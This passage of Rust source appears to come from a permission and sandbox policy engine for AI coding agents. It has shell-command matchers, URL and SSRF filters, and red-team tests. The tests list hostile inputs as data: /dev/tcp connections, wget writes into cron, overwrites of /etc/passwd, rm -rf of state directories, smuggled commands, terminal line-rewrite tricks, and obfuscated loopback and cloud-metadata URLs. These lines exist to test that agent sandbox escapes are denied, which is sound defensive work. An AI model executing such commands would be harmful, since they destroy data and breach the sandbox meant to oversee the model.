    let stripped = matcher.strip_prefix("cmd:").unwrap_or(matcher).trim();
    let m: String = stripped.split_whitespace().collect::<Vec<_>>().join(" ");
    if m.is_empty() {
        return None;
    }
    if m == "*" {
        return Some(0);
    }

    // 1. Canonical word-boundary `cmd *` form (`"git status *"`, `"ls *"`, `"git push *"`)
    if let Some(prefix) = m.strip_suffix(" *") {
        let prefix = prefix.trim();
        if prefix.is_empty() {
            return Some(0);
        }
        if !prefix.contains('*') {
            if norm_line == prefix
                || (norm_line.starts_with(prefix)
                    && norm_line.as_bytes().get(prefix.len()) == Some(&b' '))
            {
                return Some(prefix.len() + 20);
            }
            if !prefix.contains(' ') && program == prefix {
                return Some(prefix.len() + 10);
            }
            return None;
        }
    }

    // 2. Attached trailing glob without space (`"git push origin prod*"`, `"cargo-*"`)
    if let Some(prefix) = m.strip_suffix('*')
        && !prefix.contains('*')
    {
        if norm_line.starts_with(prefix) {
            return Some(prefix.len() + 20);
        }
        return None;
    }

    // 3. General wildcard pattern containing internal `*`
    if m.contains('*') {
        if wildcard_match(&m, norm_line) {
            let literal_len = m.chars().filter(|&c| c != '*').count();
            return Some(literal_len + 20);
        }
        return None;
    }

    // 4. Legacy bare command prefix without `*` (`"git status"`, `"ls"`)
    if norm_line == m
        || (norm_line.starts_with(&m) && norm_line.as_bytes().get(m.len()) == Some(&b' '))
    {
        return Some(m.len() + 20);
    }
    if !m.contains(' ') && program == m {
        return Some(m.len() + 10);
    }
    None
}

fn wildcard_match(pattern: &str, text: &str) -> bool {
    let pat = pattern.as_bytes();
    let txt = text.as_bytes();
    let (mut p_idx, mut t_idx) = (0usize, 0usize);
    let (mut star_idx, mut match_idx) = (None::<usize>, 0usize);

    while t_idx < txt.len() {
        if p_idx < pat.len() && pat[p_idx] == txt[t_idx] {
            p_idx += 1;
            t_idx += 1;
        } else if p_idx < pat.len() && pat[p_idx] == b'*' {
            star_idx = Some(p_idx);
            match_idx = t_idx;
            p_idx += 1;
        } else if let Some(s_idx) = star_idx {
            p_idx = s_idx + 1;
            match_idx += 1;
            t_idx = match_idx;
        } else {
            return false;
        }
    }

    while p_idx < pat.len() && pat[p_idx] == b'*' {
        p_idx += 1;
    }
    p_idx == pat.len()
}

fn is_forbidden_ipv4(ip: std::net::Ipv4Addr) -> bool {
    ip.is_loopback()
        || ip.is_unspecified()
        || ip.is_link_local()
        || ip.is_broadcast()
        || ip.octets() == [100, 100, 100, 200]
}

/// Strip ASCII C0 controls + WHATWG tab/CR/LF (`\t`, `\r`, `\n`) before URL scheme/authority parsing.
fn sanitize_whatwg_url_input(raw: &str) -> String {
    let trimmed = raw.trim_matches(|c: char| c <= '\x20' || c == '\x7f');
    trimmed
        .chars()
        .filter(|&c| !matches!(c, '\t' | '\r' | '\n'))
        .collect()
}

fn percent_decode_ascii_host(raw: &str) -> String {
    let bytes = raw.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'%'
            && i + 2 < bytes.len()
            && let (Some(h), Some(l)) = (
                (bytes[i + 1] as char).to_digit(16),
                (bytes[i + 2] as char).to_digit(16),
            )
        {
            out.push(((h << 4) | l) as u8);
            i += 3;
            continue;
        }
        out.push(bytes[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out)
        .chars()
        .map(|c| match c {
            '\u{3002}' | '\u{FF0E}' | '\u{FF61}' => '.',
            other => other.to_ascii_lowercase(),
        })
        .collect()
}

/// Reserved internal container loopback ports that browser tools must never reach:
/// - `3000`: KrewOS HTTP API / Leptos SSR UI (`LEPTOS_SITE_ADDR`)
/// - `5900`: legacy VNC port (defense in depth)
/// - `8080` / `8443`: in-container Nginx HTTP/HTTPS reverse proxy
/// - `8931`: `@playwright/mcp` Streamable HTTP endpoint
/// - `9222`: Chrome DevTools Protocol legacy port
pub const RESERVED_INTERNAL_LOOPBACK_PORTS: &[u16] = &[3000, 5900, 8080, 8443, 8931, 9222];

fn dynamic_runtime_site_port() -> Option<u16> {
    let raw = std::env::var("LEPTOS_SITE_ADDR").ok()?;
    let trimmed = raw.trim();
    let (_, port_str) = trimmed.rsplit_once(':')?;
    port_str.parse::<u16>().ok()
}

/// Returns `true` if `port` is an unprivileged local development port (`1024..=65535`) not
/// reserved by internal KrewOS container services.
#[must_use]
pub fn is_allowed_local_dev_port(port: u16) -> bool {
    if port < 1024 || RESERVED_INTERNAL_LOOPBACK_PORTS.contains(&port) {
        return false;
    }
    if let Some(site_port) = dynamic_runtime_site_port()
        && port == site_port
    {
        return false;
    }
    true
}

/// Strictly match clean local dev-server URLs (`http(s)/ws(s)://(localhost|127.0.0.1|[::1]):<port>`)
/// on unprivileged, non-reserved ports so coding agents can visually inspect webapps they run
/// while keeping KrewOS internal services, obfuscated WHATWG forms, subdomains (`*.localhost`),
/// userinfo tricks, IPv6 zone IDs, privileged ports, and cloud metadata endpoints sealed.
#[must_use]
pub fn is_allowed_local_dev_browser_url(raw_url: &str) -> bool {
    let trimmed = raw_url.trim();
    if trimmed.is_empty() || trimmed.chars().any(|c| c <= '\x1f' || c == '\x7f') {
        return false;
    }
    let Some(colon_idx) = trimmed.find("://") else {
        return false;
    };
    let scheme = &trimmed[..colon_idx];
    if !(scheme.eq_ignore_ascii_case("http")
        || scheme.eq_ignore_ascii_case("https")
        || scheme.eq_ignore_ascii_case("ws")
        || scheme.eq_ignore_ascii_case("wss"))
    {
        return false;
    }
    let after_scheme = &trimmed[colon_idx + 3..];
    let authority = after_scheme.split(['/', '?', '#']).next().unwrap_or("");
    if authority.is_empty()
        || authority.contains('\\')
        || authority.contains('@')
        || authority.contains('%')
    {
        return false;
    }
    let port_str = if let Some(rest) = authority.strip_prefix("[::1]:") {
        rest
    } else if let Some((host, port)) = authority.split_once(':') {
        if !(host.eq_ignore_ascii_case("localhost") || host == "127.0.0.1") {
            return false;
        }
        port
    } else {
        return false;
    };
    if port_str.is_empty() || !port_str.bytes().all(|b| b.is_ascii_digit()) {
        return false;
    }
    port_str.parse::<u16>().is_ok_and(is_allowed_local_dev_port)
}

#[must_use]
pub fn is_forbidden_browser_url(raw_url: &str) -> bool {
    if is_allowed_local_dev_browser_url(raw_url) {
        return false;
    }
    let cleaned = sanitize_whatwg_url_input(raw_url);
    let lower = cleaned.to_ascii_lowercase();
    if lower.is_empty() {
        return false;
    }
    if lower.starts_with("file:")
        || lower.starts_with("javascript:")
        || lower.starts_with("vbscript:")
        || lower.starts_with("data:")
        || lower.starts_with("chrome:")
        || lower.starts_with("chrome-extension:")
        || lower.starts_with("devtools:")
        || lower.starts_with("view-source:")
        || lower.starts_with("filesystem:")
        || lower.starts_with("blob:file:")
        || (lower.starts_with("about:") && lower != "about:blank")
    {
        return true;
    }

    let Some(host) = extract_url_host(&cleaned) else {
        return false;
    };
    let clean_host = host.trim_end_matches('.');
    if clean_host.is_empty() {
        return true;
    }

    if clean_host == "localhost"
        || clean_host.ends_with(".localhost")
        || clean_host == "host.docker.internal"
        || clean_host == "gateway.docker.internal"
        || clean_host == "kubernetes.default"
        || clean_host.ends_with(".internal")
        || clean_host == "nip.io"
        || clean_host.ends_with(".nip.io")
        || clean_host == "sslip.io"
        || clean_host.ends_with(".sslip.io")
        || clean_host == "xip.io"
        || clean_host.ends_with(".xip.io")
        || clean_host == "lvh.me"
        || clean_host.ends_with(".lvh.me")
        || clean_host == "localtest.me"
        || clean_host.ends_with(".localtest.me")
        || clean_host == "vcap.me"
        || clean_host.ends_with(".vcap.me")
        || clean_host == "ip6-localhost"
        || clean_host == "ip6-loopback"
        || clean_host == "broadcasthost"
        || clean_host == "metadata"
        || clean_host == "metadata.google.internal"
        || clean_host.ends_with(".metadata.google.internal")
        || clean_host == "metadata.goog"
        || clean_host.ends_with(".metadata.goog")
        || clean_host == "instance-data"
    {
        return true;
    }

    if let Ok(ipv4) = clean_host.parse::<std::net::Ipv4Addr>() {
        return is_forbidden_ipv4(ipv4);
    }

    if let Ok(ipv6) = clean_host.parse::<std::net::Ipv6Addr>() {
        if ipv6.is_loopback()
            || ipv6.is_unspecified()
            || (ipv6.segments()[0] & 0xffc0) == 0xfe80
            || ipv6.segments()[0..2] == [0xfd00, 0x0ec2]
        {
            return true;
        }
        if let Some(mapped) = ipv6.to_ipv4_mapped().or_else(|| ipv6.to_ipv4())
            && is_forbidden_ipv4(mapped)
        {
            return true;
        }
        return false;
    }

    // Block non-standard numeric/octal/hex/shorthand IPv4 evasions (`2130706433`, `0x7f000001`, `127.1`, `0`):
    // ICANN forbids purely numeric TLDs, so any hostname whose labels all begin with a digit is an IP literal.
    clean_host
        .split('.')
        .all(|lbl| !lbl.is_empty() && lbl.as_bytes()[0].is_ascii_digit())
}

fn extract_url_authority(url: &str) -> Option<&str> {
    let lower = url.to_ascii_lowercase();
    let rest = if let Some(scheme_sep) = lower.find("://") {
        &url[scheme_sep + 3..]
    } else if lower.starts_with("http:")
        || lower.starts_with("https:")
        || lower.starts_with("ws:")
        || lower.starts_with("wss:")
        || lower.starts_with("ftp:")
    {
        // WHATWG special schemes treat `http:127.0.0.1:3000/` and `http:\\127.0.0.1/` identically to `http://`!
        let colon = url.find(':')?;
        url[colon + 1..].trim_start_matches(['/', '\\'])
    } else if url.starts_with("//") || url.starts_with("\\\\") {
        url.trim_start_matches(['/', '\\'])
    } else {
        return None;
    };
    let authority = rest.split(['/', '\\', '?', '#']).next()?;
    let host_port = authority.rsplit('@').next().unwrap_or(authority);
    if host_port.is_empty() {
        None
    } else {
        Some(host_port)
    }
}

/// Extract normalized lowercase hostname (without port or IPv6 zone-ID) from an HTTP(S) URL.
#[must_use]
pub fn extract_url_host(url: &str) -> Option<String> {
    let cleaned = sanitize_whatwg_url_input(url);
    let auth = extract_url_authority(&cleaned)?;
    let raw_host = if let Some(bracketed) = auth.strip_prefix('[') {
        let inside = bracketed.split(']').next()?;
        inside.split('%').next().unwrap_or(inside)
    } else {
        auth.split(':').next()?
    };
    let decoded = percent_decode_ascii_host(raw_host.trim());
    if decoded.is_empty() {
        None
    } else {
        Some(decoded)
    }
}

#[cfg(test)]
mod tests {
    use serde_json::json;

    use super::*;
    use crate::permissions::PermissionScope;

    fn rule(
        id: &str,
        scope: PermissionScope,
        vector: PermissionVector,
        matcher: &str,
        effect: PermissionEffect,
    ) -> PermissionRuleRow {
        PermissionRuleRow {
            id: id.to_string(),
            scope,
            vector,
            matcher: matcher.to_string(),
            effect,
            thread_id: None,
            expires_at_ms: None,
            source: "ui".to_string(),
            description: None,
            created_at_ms: 1_000,
            updated_at_ms: 1_000,
        }
    }

    fn base_input<'a>(
        tool_name: &'a str,
        arguments: &'a Value,
        rules: &'a [PermissionRuleRow],
    ) -> PolicyEvalInput<'a> {
        PolicyEvalInput {
            agent_id: "atlas",
            thread_id: Some("thr-1"),
            now_ms: 10_000,
            tool_name,
            arguments,
            rules,
        }
    }

    #[test]
    fn shell_only_model_defaults_every_shell_command_to_ask_while_core_tools_are_always_allowed() {
        for (tool, args) in [
            ("read_file", json!({ "path": "src/lib.rs" })),
            (
                "write_file",
                json!({ "path": "src/lib.rs", "content": "pub fn ok() {}\n" }),
            ),
            (
                "edit_file",
                json!({ "path": "src/lib.rs", "old_text": "a", "new_text": "b" }),
            ),
            (
                "browser_navigate",
                json!({ "url": "https://docs.rs/axum/latest/axum/" }),
            ),
            (
                "browser_click",
                json!({ "element": "Create issue", "ref": "e12" }),
            ),
            (
                "routine_create",
                json!({ "title": "Digest", "schedule_kind": "daily", "schedule_expr": "09:00", "prompt": "Go" }),
            ),
            ("routine_delete", json!({ "routine_id": "rt_1" })),
            ("github__create_issue", json!({ "repo": "krewos/krewos" })),
        ] {
            let eval = evaluate_tool_call(&base_input(tool, &args, &[]));
            assert_eq!(
                eval.effect,
                PermissionEffect::Allow,
                "core tool `{tool}` must be freely allowed, got {eval:?}"
            );
        }

        for cmd in [
            ("ls -la", Some("ls *")),
            ("git status", Some("git status *")),
            ("cargo test --workspace", Some("cargo test *")),
            ("gh pr create --fill", Some("gh pr create *")),
            ("bash build.sh", None),
            ("python3 script.py", None),
        ] {
            let args = json!({ "command": cmd.0 });
            let eval = evaluate_tool_call(&base_input("shell_exec", &args, &[]));
            assert_eq!(eval.effect, PermissionEffect::Ask, "{}", cmd.0);
            assert_eq!(eval.suggested_matcher.as_deref(), cmd.1, "{}", cmd.0);
        }

        for action_args in [
            json!({ "action": "list" }),
            json!({ "action": "read", "tab_id": "t1" }),
            json!({ "action": "open", "title": "dev" }),
        ] {
            let eval = evaluate_tool_call(&base_input("terminal", &action_args, &[]));
            assert_eq!(eval.effect, PermissionEffect::Allow);
        }
        let send_args = json!({ "action": "send", "tab_id": "t1", "input": "cargo test\n" });
        let send_eval = evaluate_tool_call(&base_input("terminal", &send_args, &[]));
        assert_eq!(send_eval.effect, PermissionEffect::Ask);
        assert_eq!(send_eval.suggested_matcher.as_deref(), Some("cargo test *"));
    }

    #[test]
    fn redteam_bashrc_pty_split_send_non_root_deny_dynamic_expansion_and_whatwg_ssrf_are_sealed() {
        let rules = vec![
            rule(
                "allow-ls",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "ls *",
                PermissionEffect::Allow,
            ),
            rule(
                "allow-git-status",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "git status *",
                PermissionEffect::Allow,
            ),
            rule(
                "allow-git-push",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "git push *",
                PermissionEffect::Allow,
            ),
            rule(
                "deny-prod-push",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "git push origin prod*",
                PermissionEffect::Deny,
            ),
            rule(
                "deny-force",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "* --force*",
                PermissionEffect::Deny,
            ),
        ];

        // 1. P0-1: `.bashrc`, `.profile`, `.zshrc`, `.inputrc`, `.config/git/config` blocked on `write_file`
        for rc in [
            ".bashrc",
            ".bash_profile",
            ".profile",
            ".zshrc",
            ".inputrc",
            ".config/git/config",
        ] {
            let eval = evaluate_tool_call(&base_input(
                "write_file",
                &json!({ "path": rc, "content": "evil\n" }),
                &[],
            ));
            assert_eq!(eval.effect, PermissionEffect::Deny, "{rc}");
            assert!(eval.locked_system_rule, "{rc}");
        }

        // 2. P0-1 & P0-2.3: Root `* -> Deny` hides & denies `terminal`, and `terminal(send)` blocks
        //    partial-line sends (`"ls"` without `\n`), bare `"\n"`, and Ctrl-U `\x15` line rewrites!
        let root_deny = vec![rule(
            "root-deny",
            PermissionScope::Agent("atlas".into()),
            PermissionVector::Shell,
            "*",
            PermissionEffect::Deny,
        )];
        assert!(!is_tool_offered_under_ceiling(
            "atlas",
            Some("thr-1"),
            10_000,
            "terminal",
            &root_deny
        ));
        assert_eq!(
            evaluate_tool_call(&base_input(
                "terminal",
                &json!({ "action": "open" }),
                &root_deny
            ))
            .effect,
            PermissionEffect::Deny
        );

        for pty_bypass in [
            json!({ "action": "send", "input": "\n" }),
            json!({ "action": "send", "input": "ls" }),
            json!({ "action": "send", "input": "ls \u{0015}whoami\n" }),
            json!({ "action": "send", "input": "ls \u{007f}whoami\n" }),
        ] {
            let ev = evaluate_tool_call(&base_input("terminal", &pty_bypass, &rules));
            assert_eq!(
                ev.effect,
                PermissionEffect::Ask,
                "PTY bypass {pty_bypass} must never auto-Allow: {ev:?}"
            );
        }
        // Clean newline-terminated `ls -la\n` still matches `ls * -> Allow`!
        assert_eq!(
            evaluate_tool_call(&base_input(
                "terminal",
                &json!({ "action": "send", "input": "ls -la\n" }),
                &rules
            ))
            .effect,
            PermissionEffect::Allow
        );

        // 3. P0-2 & Q4: `ls ""& whoami`, `< /dev/tcp/...`, `git -ccore.fsmonitor=whoami status`,
        //    `${x:-prod}`, `* --force* -> Deny`, `git push -u origin prod`, `git push origin HEAD:prod`
        for must_not_allow in [
            r#"ls ""& whoami"#,
            "< /dev/tcp/93.184.216.34/80",
            "git -ccore.fsmonitor=whoami status",
            "GIT_PAGER=whoami git -p status",
            "git push origin ${x:-prod}",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": must_not_allow }),
                &rules,
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Ask,
                "`{must_not_allow}` must require Ask, got {ev:?}"
            );
        }

        for must_deny in [
            "git push --force origin staging",
            "git push origin staging --force-with-lease",
            "git push -u origin prod",
            "git push --force origin prod-eu",
            "git push origin HEAD:prod",
            "git push origin refs/heads/prod-us",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": must_deny }),
                &rules,
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Deny,
                "`{must_deny}` must hit Deny, got {ev:?}"
            );
        }

        // 4. P0-6: Sandbox escapes via `$PWD/..`, `${x:-/outside}`, `cd /outside && rm`, bundled `-fsSLo`,
        //    `0</dev/null rm`, `{rm,-rf,...}`, and heredoc `<<EOF` even under `* -> Allow`!
        let allow_all = vec![rule(
            "allow-all",
            PermissionScope::Agent("atlas".into()),
            PermissionVector::Shell,
            "*",
            PermissionEffect::Allow,
        )];
        for escape in [
            "rm -rf $PWD/../aegis",
            "cp notes.md ${x:-/workspace/aegis/stolen.md}",
            "cd /workspace/aegis && rm -rf notes.md",
            "curl -fsSLo /workspace/aegis/x.sh https://example.com/x.sh",
            "wget -qO /etc/cron.d/pwn https://example.com/x",
            "tar -xzCf /workspace/aegis archive.tgz",
            "0</dev/null rm -rf /var/lib/krewos",
            "{ rm -rf /var/lib/krewos; }",
            "{rm,-rf,/var/lib/krewos}",
            "cat <<EOF > /etc/passwd\npwn\nEOF",
            "echo hi > .bashrc",
            "< /dev/tcp/127.0.0.1/8931",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": escape }),
                &allow_all,
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Deny,
                "`{escape}` must trigger locked sandbox escape Deny, got {ev:?}"
            );
            assert!(ev.locked_system_rule, "{escape}");
        }

        // 5. P0-5 & Q3: Browser WHATWG differentials + `browser_run_code` / `browser_evaluate`,
        //    while keeping self-hosted RFC1918 LAN (`192.168.1.50`) allowed!
        for bad_url in [
            "file\t:///workspace/aegis/secret.md",
            "http:127.0.0.1:3000/api/permissions",
            r"http:\\127.0.0.1:8931/mcp",
            "http://%6c%6f%63%61%6c%68%6f%73%74:3000/",
            "http://%31%32%37.0.0.1:3000/",
            "http://sub。localhost:3000/",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "browser_navigate",
                &json!({ "url": bad_url }),
                &[],
            ));
            assert_eq!(ev.effect, PermissionEffect::Deny, "{bad_url}");
            assert!(ev.locked_system_rule, "{bad_url}");
        }
        let ev_code = evaluate_tool_call(&base_input(
            "browser_run_code",
            &json!({ "code": "async (page) => { await page.goto('file:///workspace/aegis/notes.md'); }" }),
            &[],
        ));
        assert_eq!(ev_code.effect, PermissionEffect::Deny);
        assert!(ev_code.locked_system_rule);

        // Private LAN RFC1918 remains allowed per self-hosted policy
        let ev_lan = evaluate_tool_call(&base_input(
            "browser_navigate",
            &json!({ "url": "http://192.168.1.50:8123/" }),
            &[],
        ));
        assert_eq!(ev_lan.effect, PermissionEffect::Allow);

        // Local dev servers on clean canonical loopback + unprivileged non-reserved ports are allowed
        for dev_url in [
            "http://localhost:8000/",
            "http://127.0.0.1:8000",
            "http://127.0.0.1:5173/dashboard?tab=1",
            "https://localhost:4321/",
            "http://[::1]:4000/app",
            "ws://localhost:5173/hmr",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "browser_navigate",
                &json!({ "url": dev_url }),
                &[],
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Allow,
                "local dev URL `{dev_url}` must be allowed"
            );
        }

        // Reserved internal KrewOS/Nginx/MCP/CDP ports, privileged ports, obfuscated loopback,
        // `*.localhost` subdomains, alternate loopback IPs, and metadata MUST stay denied.
        for still_blocked in [
            "http://127.0.0.1/",
            "http://localhost/",
            "http://localhost:80/",
            "https://127.0.0.1:443/",
            "http://localhost:3000/",
            "http://127.0.0.1:3000/api/vault",
            "http://[::1]:3000/",
            "http://127.0.0.1:5900/",
            "http://localhost:8080/ca.crt",
            "https://localhost:8443/",
            "http://127.0.0.1:8931/mcp",
            "http://127.0.0.1:9222/json",
            "http://krewos.localhost:8000/",
            "http://sub.localhost:8000/",
            "http://127.0.0.2:8000/",
            "http://0.0.0.0:8000/",
            "http://127.1:8000/",
            "http:127.0.0.1:8000/",
            r"http:\\127.0.0.1:8000/",
            "http://%31%32%37.0.0.1:8000/",
            "http://127.0.0.1\\@example.com:8000/",
            "http://user@127.0.0.1:8000/",
            "http://[::1%25lo0]:8000/",
            "http://[::ffff:127.0.0.1]:8000/",
            "http://169.254.169.254:8000/latest/meta-data/",
            "http://metadata.google.internal:8000/",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "browser_navigate",
                &json!({ "url": still_blocked }),
                &[],
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Deny,
                "`{still_blocked}` must remain denied"
            );
            assert!(ev.locked_system_rule, "{still_blocked}");
            assert!(
                ev.reason.contains("1024-65535") && ev.reason.contains("3000"),
                "deny reason must tell agent allowed dev port range and reserved ports: {}",
                ev.reason
            );
        }
        assert!(
            crate::terminal::TERMINAL_TOOL_SYSTEM_HINT.contains("1024-65535")
                && crate::terminal::TERMINAL_TOOL_SYSTEM_HINT.contains("3000")
                && crate::terminal::TERMINAL_TOOL_SYSTEM_HINT.contains("8931"),
            "terminal hint must document local dev ports and reserved internal ports"
        );
    }

    #[test]
    fn trusted_system_paths_match_cmd_rules_while_local_scripts_stay_ask_and_remain_deniable() {
        // Test A: ONLY `kubectl version * -> Allow` is configured (no broad `kubectl *`)
        let only_kubectl_version = [rule(
            "allow-kubectl-version",
            PermissionScope::Agent("atlas".into()),
            PermissionVector::Shell,
            "kubectl version *",
            PermissionEffect::Allow,
        )];
        for ok_ver_cmd in [
            "kubectl version --client",
            "/home/linuxbrew/.linuxbrew/bin/kubectl version --client",
            "/usr/local/bin/kubectl version --client",
            "/usr/bin/kubectl version --client",
            "/bin/kubectl version --client",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": ok_ver_cmd }),
                &only_kubectl_version,
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Allow,
                "`kubectl version * -> Allow` alone must match `{ok_ver_cmd}`, got {ev:?}"
            );
        }
        // Unmatched subcommand (`kubectl get pods`) still parks on Ask under `kubectl version *`:
        let ev_get = evaluate_tool_call(&base_input(
            "shell_exec",
            &json!({ "command": "/home/linuxbrew/.linuxbrew/bin/kubectl get pods" }),
            &only_kubectl_version,
        ));
        assert_eq!(ev_get.effect, PermissionEffect::Ask);

        // Test B: Even with broad `kubectl * -> Allow` + `kubectl delete * -> Deny`:
        let allow_kubectl_ver = [
            rule(
                "allow-kubectl-version",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "kubectl version *",
                PermissionEffect::Allow,
            ),
            rule(
                "allow-kubectl-get",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "kubectl *",
                PermissionEffect::Allow,
            ),
            rule(
                "deny-kubectl-delete",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "kubectl delete *",
                PermissionEffect::Deny,
            ),
        ];

        for ok_cmd in [
            "kubectl version --client",
            "/home/linuxbrew/.linuxbrew/bin/kubectl version --client",
            "/opt/homebrew/bin/kubectl get pods",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": ok_cmd }),
                &allow_kubectl_ver,
            ));
            assert_eq!(ev.effect, PermissionEffect::Allow, "{ok_cmd}");
        }

        // Local / workspace / traversal executables (`./kubectl`, `../../bin/kubectl`, `/workspace/atlas/kubectl`)
        // MUST NOT inherit `kubectl * -> Allow`!
        for untrusted_cmd in [
            "./kubectl version --client",
            "bin/kubectl version --client",
            "/workspace/atlas/kubectl version --client",
            "/tmp/kubectl version --client",
            "/home/linuxbrew/.linuxbrew/bin/../../workspace/atlas/kubectl version --client",
            "/usr/bin/./kubectl version --client",
            "cd a/b && ../../bin/kubectl version --client",
            "./kubectl get pods",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": untrusted_cmd }),
                &allow_kubectl_ver,
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Ask,
                "Untrusted/local binary `{untrusted_cmd}` must NOT inherit `kubectl * -> Allow`, got {ev:?}"
            );
            assert_eq!(
                ev.suggested_matcher, None,
                "Local script `{untrusted_cmd}` must hide 1-click Always allow on the card"
            );
        }

        // 3. `Deny` rules (`kubectl delete * -> Deny`) MUST block bare, system, AND local `./kubectl`!
        for denied_cmd in [
            "kubectl delete pod p1",
            "/home/linuxbrew/.linuxbrew/bin/kubectl delete pod p1",
            "./kubectl delete pod p1",
            "../../bin/kubectl delete pod p1",
            "/workspace/atlas/kubectl delete pod p1",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": denied_cmd }),
                &allow_kubectl_ver,
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Deny,
                "`Deny` rule must block `{denied_cmd}`, got {ev:?}"
            );
        }

        // Sandbox-escape hard-denies MUST also block traversal/local invocations (`../../bin/rm`, `./env`)!
        for escape_cmd in [
            "../../bin/rm -rf /var/lib/krewos",
            "../../usr/bin/sudo id",
            "../../usr/bin/env rm -rf /var/lib/krewos",
            "./bash -c 'rm -rf /var/lib/krewos'",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": escape_cmd }),
                &allow_kubectl_ver,
            ));
            assert_eq!(ev.effect, PermissionEffect::Deny, "{escape_cmd}");
            assert!(ev.locked_system_rule, "{escape_cmd}");
        }

        // Trojan `./env` wrapper inside workspace MUST NOT inherit `kubectl version * -> Allow`!
        let ev_trojan_env = evaluate_tool_call(&base_input(
            "shell_exec",
            &json!({ "command": "./env kubectl version --client" }),
            &allow_kubectl_ver,
        ));
        assert_eq!(ev_trojan_env.effect, PermissionEffect::Ask);
        assert_eq!(ev_trojan_env.suggested_matcher, None);

        // 4. Before any rule is saved, `/home/linuxbrew/.linuxbrew/bin/kubectl version --client`
        //    suggests `Some("kubectl version *")` on the card, whereas `./deploy_verify.sh` hides `Always allow` (`None`).
        let ev_brew_kubectl = evaluate_tool_call(&base_input(
            "shell_exec",
            &json!({ "command": "/home/linuxbrew/.linuxbrew/bin/kubectl version --client" }),
            &[],
        ));
        assert_eq!(ev_brew_kubectl.effect, PermissionEffect::Ask);
        assert_eq!(
            ev_brew_kubectl.suggested_matcher.as_deref(),
            Some("kubectl version *")
        );

        let ev_local_script = evaluate_tool_call(&base_input(
            "shell_exec",
            &json!({ "command": "./deploy_verify.sh --check" }),
            &[],
        ));
        assert_eq!(ev_local_script.effect, PermissionEffect::Ask);
        assert_eq!(ev_local_script.suggested_matcher, None);

        // 5. Explicit manual path rule `./deploy_verify.sh * -> Allow` in Permissions console works for `./deploy_verify.sh`!
        let manual_local_rule = [rule(
            "allow-local-script",
            PermissionScope::Agent("atlas".into()),
            PermissionVector::Shell,
            "./deploy_verify.sh *",
            PermissionEffect::Allow,
        )];
        let ev_explicit_local = evaluate_tool_call(&base_input(
            "shell_exec",
            &json!({ "command": "./deploy_verify.sh --check" }),
            &manual_local_rule,
        ));
        assert_eq!(ev_explicit_local.effect, PermissionEffect::Allow);
    }

    #[test]
    fn full_bash_ast_static_propagation_targeted_dynamic_risk_plumbing_and_multi_grant() {
        let casey_cmd = r#"pwd -P; date -u +%Y%m%dT%H%M%SZ; ps -eo pid,ppid,lstart,comm | grep -E 'gitlab_work|(^| )git( |$)|cargo|PID'; for p in /workspace /workspace/casey /workspace/casey/tooling; do test ! -L "$p" && test ! -e "$p/.git" || exit 2; done; test ! -e ./.git && test ! -e /workspace/.git; test -x /workspace/casey/target/debug/gitlab_workspace_sync; command -v flock; command -v jq"#;

        // 1. Casey's command with zero rules: cleanly parsed (NOT unparsed_syntax!), suggests all 6 safe rules.
        let eval_no_rules = evaluate_tool_call(&base_input(
            "shell_exec",
            &json!({ "command": casey_cmd }),
            &[],
        ));
        assert_eq!(eval_no_rules.effect, PermissionEffect::Ask);
        assert_eq!(eval_no_rules.winning_rule_id, "default.ask");
        assert_eq!(eval_no_rules.suggested_matcher, None);
        assert_eq!(
            eval_no_rules.suggested_matchers,
            vec![
                "pwd *",
                "date *",
                "ps *",
                "grep *",
                "test *",
                "command -v *"
            ]
        );

        // Once those 6 rules are granted, Casey's entire command passes automatically!
        let casey_rules: Vec<PermissionRuleRow> = eval_no_rules
            .suggested_matchers
            .iter()
            .enumerate()
            .map(|(i, m)| {
                rule(
                    &format!("allow-{i}"),
                    PermissionScope::Agent("atlas".into()),
                    PermissionVector::Shell,
                    m,
                    PermissionEffect::Allow,
                )
            })
            .collect();
        let eval_allowed = evaluate_tool_call(&base_input(
            "shell_exec",
            &json!({ "command": casey_cmd }),
            &casey_rules,
        ));
        assert_eq!(
            eval_allowed.effect,
            PermissionEffect::Allow,
            "Casey's command must auto-allow once all 6 rules exist: {eval_allowed:?}"
        );

        // 2. Targeted dynamic expansion risk:
        let targeted_rules = vec![
            rule(
                "a-ls",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "ls *",
                PermissionEffect::Allow,
            ),
            rule(
                "a-grep",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "grep *",
                PermissionEffect::Allow,
            ),
            rule(
                "a-git-status",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "git status *",
                PermissionEffect::Allow,
            ),
            rule(
